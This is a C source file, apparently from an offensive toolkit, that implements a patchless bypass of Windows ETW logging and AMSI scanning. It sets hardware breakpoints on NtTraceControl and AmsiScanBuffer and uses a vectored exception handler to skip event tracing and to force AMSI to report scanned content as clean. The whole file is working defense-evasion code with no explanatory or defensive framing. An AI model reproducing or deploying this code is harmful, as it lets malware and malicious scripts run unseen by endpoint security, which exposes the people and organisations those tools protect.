// evasion_etw_amsi.c — Patchless ETW/AMSI Bypass via Hardware Breakpoints
// Source: https://github.com/TheEnergyStory/PatchlessEtwAndAmsiBypass
// License: BSD-3-Clause
// Technique: VEH + Dr0/Dr1/Dr7 + NtContinue
#include "global.h"

#if defined(ENABLE_ETW_BYPASS) || defined(ENABLE_AMSI_BYPASS)

PVOID g_pNtTraceControl = NULL;
PVOID g_pAmsiScanBuffer = NULL;

static ULONG VehHandler(PEXCEPTION_POINTERS pExInfo) {
    if (pExInfo->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP)
        return EXCEPTION_CONTINUE_SEARCH;

    PVOID addr = pExInfo->ExceptionRecord->ExceptionAddress;
    PCONTEXT ctx = pExInfo->ContextRecord;

#ifdef ENABLE_ETW_BYPASS
    if (addr == g_pNtTraceControl) {
        DebugLog("[ETW] Intercepted NtTraceControl — returning immediately");
        ULONG_PTR ret = *(ULONG_PTR*)ctx->Rsp;
        ctx->Rip = ret;
        ctx->Rsp += 8;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
#endif

#ifdef ENABLE_AMSI_BYPASS
    if (addr == g_pAmsiScanBuffer) {
        DebugLog("[AMSI] Intercepted AmsiScanBuffer — forcing AMSI_RESULT_CLEAN");
        PULONG pResult = *(PULONG*)(ctx->Rsp + 48);
        *pResult = 0; // AMSI_RESULT_CLEAN
        ULONG_PTR ret = *(ULONG_PTR*)ctx->Rsp;
        ctx->Rip = ret;
        ctx->Rsp += 8;
        ctx->Rax = S_OK;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
#endif

    return EXCEPTION_CONTINUE_SEARCH;
}

BOOL SetupPatchlessBypass(BOOL bEtw, BOOL bAmsi) {
    HMODULE hNtDll = GetModuleHandleA("ntdll.dll");
    if (!hNtDll) return FALSE;

    DebugLog("[*] Registering VEH handler for patchless bypass");
    PVOID pHandler = AddVectoredExceptionHandler(1, (PVECTORED_EXCEPTION_HANDLER)VehHandler);
    if (!pHandler) {
        DebugLog("[-] AddVectoredExceptionHandler failed");
        return FALSE;
    }

    CONTEXT ctx = { .ContextFlags = CONTEXT_DEBUG_REGISTERS };
    if (!GetThreadContext(GetCurrentThread(), &ctx)) {
        DebugLog("[-] GetThreadContext failed");
        return FALSE;
    }

    ctx.Dr0 = 0; ctx.Dr1 = 0; ctx.Dr7 = 0;

#ifdef ENABLE_ETW_BYPASS
    if (bEtw) {
        g_pNtTraceControl = GetProcAddress(hNtDll, "NtTraceControl");
        if (!g_pNtTraceControl) { DebugLog("[-] NtTraceControl not found"); return FALSE; }
        ctx.Dr0 = (ULONG_PTR)g_pNtTraceControl;
        ctx.Dr7 |= 0x1; // Local enable Dr0
        DebugLog("[+] HW breakpoint set on NtTraceControl (Dr0)");
    }
#endif

#ifdef ENABLE_AMSI_BYPASS
    if (bAmsi) {
        HMODULE hAmsi = LoadLibraryA("amsi.dll");
        if (!hAmsi) { DebugLog("[-] amsi.dll load failed"); return FALSE; }
        g_pAmsiScanBuffer = GetProcAddress(hAmsi, "AmsiScanBuffer");
        if (!g_pAmsiScanBuffer) { DebugLog("[-] AmsiScanBuffer not found"); return FALSE; }
        ctx.Dr1 = (ULONG_PTR)g_pAmsiScanBuffer;
        ctx.Dr7 |= 0x4; // Local enable Dr1
        DebugLog("[+] HW breakpoint set on AmsiScanBuffer (Dr1)");
    }
#endif

    PFN_NtContinue pfnNtContinue = (PFN_NtContinue)GetProcAddress(hNtDll, "NtContinue");
    if (!pfnNtContinue) { DebugLog("[-] NtContinue not found"); return FALSE; }

    DebugLog("[*] Activating HW breakpoints via NtContinue");
    NTSTATUS status = pfnNtContinue(&ctx, FALSE);
    if (status != 0) {
        DebugLog("[-] NtContinue failed");
        return FALSE;
    }

    return TRUE;
}

#endif // ENABLE_ETW_BYPASS || ENABLE_AMSI_BYPASS
